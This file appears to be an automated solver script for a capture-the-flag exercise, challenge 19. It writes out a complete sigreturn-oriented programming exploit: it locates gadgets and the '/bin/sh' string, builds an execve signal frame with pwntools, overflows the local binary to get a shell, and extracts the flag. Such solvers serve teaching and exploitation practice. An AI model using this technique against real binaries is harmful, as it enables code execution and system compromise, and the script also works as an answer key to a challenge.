#!/usr/bin/env bash
# 19 SROP: ROPgadget finds 'pop rax; ret' and 'syscall' (it lists syscall as a gadget on its own), strings
# finds "/bin/sh"; the signal frame layout has no stock CLI, so pwntools' SigreturnFrame builds it.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=19; cd ../public/$N
pr=$(ROPgadget --binary chall --only "pop|ret" | awk '/: pop rax ; ret$/ && !f {print $1; f=1}')
sc=$(ROPgadget --binary chall | awk '/: syscall$/ && !f {print $1; f=1}')
binsh=0x$(strings -a -t x chall | awk '$2=="/bin/sh"{print $1}')
binsh=$(printf '0x%x' $(( binsh + 0x400000 )))     # file offset -> address (no PIE, .rodata mapped 1:1 from 0x400000)
off=$(( $(objdump -d -M intel chall | awk '/<vuln>:/,/^$/' | grep -o 'rbp-0x[0-9a-f]*' | head -1 | cut -d- -f2) + 8 ))
echo "[*] offset $off, pop rax $pr, syscall $sc, /bin/sh $binsh"
python3 -c "import sys; from pwn import SigreturnFrame, p64, context; context.arch='amd64'
f = SigreturnFrame(); f.rax, f.rdi, f.rsi, f.rdx, f.rip = 59, $binsh, 0, 0, $sc
sys.stdout.buffer.write(b'A'*$off + p64($pr) + p64(15) + p64($sc) + bytes(f))" > /tmp/p19.bin
{ cat /tmp/p19.bin; sleep 0.3; echo 'cat flag.txt; exit'; } | ./chall | tee /tmp/o$N
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
